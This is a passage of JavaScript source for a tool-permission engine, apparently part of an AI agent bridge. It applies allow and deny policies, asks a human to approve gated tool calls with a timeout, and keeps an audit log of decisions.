    if (strict && SHELL_TOOLS.has(tool) && SHELL_META.test(key.slice(pat.length))) {
      continue;
    }
    return true;
  }
  return false;
}

export function makeEngine({ caps, toolNames, policyFile, auditFile,
                             gated = GATED, askMs = ASK_MS,
                             interactive = true }) {
  const policy = { tools: {}, allow_patterns: [], deny_patterns: [] };
  try {
    const raw = JSON.parse(fs.readFileSync(policyFile, 'utf8'));
    if (raw && typeof raw.tools === 'object' && raw.tools) {
      for (const [k, v] of Object.entries(raw.tools)) {
        if (MODES.includes(v)) policy.tools[k] = v;
      }
    }
    for (const k of ['allow_patterns', 'deny_patterns']) {
      if (raw && Array.isArray(raw[k])) {
        policy[k] = raw[k].filter((p) => typeof p === 'string');
      }
    }
  } catch {}
  const listeners = [];
  const asks = new Map();
  const recent = [];
  let askSeq = 0;
  const emit = (ev) => {
    for (const fn of listeners) {
      try { fn(ev); } catch {}
    }
  };
  const save = () => {
    try {
      fs.mkdirSync(path.dirname(policyFile), { recursive: true });
      const tmp = `${policyFile}.tmp-${process.pid}`;
      fs.writeFileSync(tmp, JSON.stringify(policy, null, 2) + '\n');
      fs.renameSync(tmp, policyFile);
    } catch {}
    emit({ t: 'policy' });
  };
  const engine = {
    caps,
    on(fn) { listeners.push(fn); },
    status(line) { emit({ t: 'status', line }); },
    policy: () => policy,
    toolNames,
    activity: () => recent,
    pending: () => [...asks.values()]
      .map(({ id, tool, target, label, deadline }) => ({ id, tool, target, label, deadline })),
    modeFor(tool, key) {
      if (patternHit(policy.deny_patterns, tool, key)) return 'deny';
      if (patternHit(policy.allow_patterns, tool, key, true)) return 'allow';
      return policy.tools[tool] || (gated.has(tool) ? 'ask' : 'allow');
    },
    setMode(tool, mode) {
      if (!MODES.includes(mode)) return;
      policy.tools[tool] = mode;
      save();
    },
    dropPattern(list, i) {
      const arr = policy[list];
      if (!Array.isArray(arr) || i < 0 || i >= arr.length) return;
      arr.splice(i, 1);
      save();
    },
    decide(id, verdict) {
      const ask = asks.get(id);
      if (!ask) return;
      if (verdict === 'always-allow') { policy.tools[ask.tool] = 'allow'; save(); }
      if (verdict === 'always-deny') { policy.tools[ask.tool] = 'deny'; save(); }
      if (verdict === 'allow-pattern') {
        // A target-less ask (tmux_list) has no command to pin a pattern to;
        // an empty-suffix entry could never match patternHit, so promote to
        // always-allow for the tool instead of persisting a dead row.
        if (!ask.target) {
          policy.tools[ask.tool] = 'allow';
          save();
        } else {
          const pat = `${ask.tool}:${ask.target}`;
          if (!policy.allow_patterns.includes(pat)) {
            policy.allow_patterns.push(pat);
            save();
          }
        }
      }
      const allow = ['allow', 'always-allow', 'allow-pattern'].includes(verdict);
      ask.settle({ allow, why: allow ? 'approved by the human' : 'denied by the human' });
    },
    gate(tool, key, label) {
      if (patternHit(policy.deny_patterns, tool, key)) {
        return Promise.resolve({ allow: false, why: 'denied by policy' });
      }
      if (patternHit(policy.allow_patterns, tool, key, true)) {
        return Promise.resolve({ allow: true, why: 'pattern' });
      }
      const mode = policy.tools[tool] || (gated.has(tool) ? 'ask' : 'allow');
      if (mode === 'allow') return Promise.resolve({ allow: true, why: 'policy' });
      if (mode === 'deny') return Promise.resolve({ allow: false, why: 'denied by policy' });
      if (!interactive) {
        return Promise.resolve({
          allow: false,
          why: `not permitted in daemon mode -- allow it in ${policyFile}`
            + ' or run the bridge interactively',
        });
      }
      return new Promise((resolve) => {
        const id = `ask${++askSeq}`;
        const ask = { id, tool, target: key, label, deadline: Date.now() + askMs };
        ask.settle = (r) => {
          if (!asks.delete(id)) return;
          clearTimeout(ask.timer);
          emit({ t: 'settled', id });
          resolve(r);
        };
        ask.timer = setTimeout(
          () => ask.settle({ allow: false, why: 'not approved within 60s' }), askMs);
        asks.set(id, ask);
        emit({ t: 'ask', ask: { id, tool, target: key, label, deadline: ask.deadline } });
      });
    },
    record(rec) {
      recent.unshift(rec);
      if (recent.length > 200) recent.pop();
      try {
        fs.mkdirSync(path.dirname(auditFile), { recursive: true });
        fs.appendFileSync(auditFile, JSON.stringify(rec) + '\n');
      } catch {}
      emit({ t: 'activity', rec });
    },
    audit(limit = 500) {
      let text = '';
      try { text = fs.readFileSync(auditFile, 'utf8'); } catch { return []; }
      const lines = text.split('\n');
      const out = [];
      for (let i = lines.length - 1; i >= 0 && out.length < limit; i--) {
        if (!lines[i]) continue;
        try { out.push(JSON.parse(lines[i])); } catch {}
      }
      return out;
    },
  };
  return engine;
}

export function decisionName(g) {
  if (g.allow) {
    return g.why === 'policy' ? 'allow'
      : g.why === 'pattern' ? 'pattern' : 'ask-allow';
  }
  if (g.why === 'denied by policy') return 'deny';
  if (g.why === 'denied by the human') return 'ask-deny';
  if (String(g.why).startsWith('not permitted in daemon mode')) return 'daemon-deny';
  return 'timeout-deny';
}
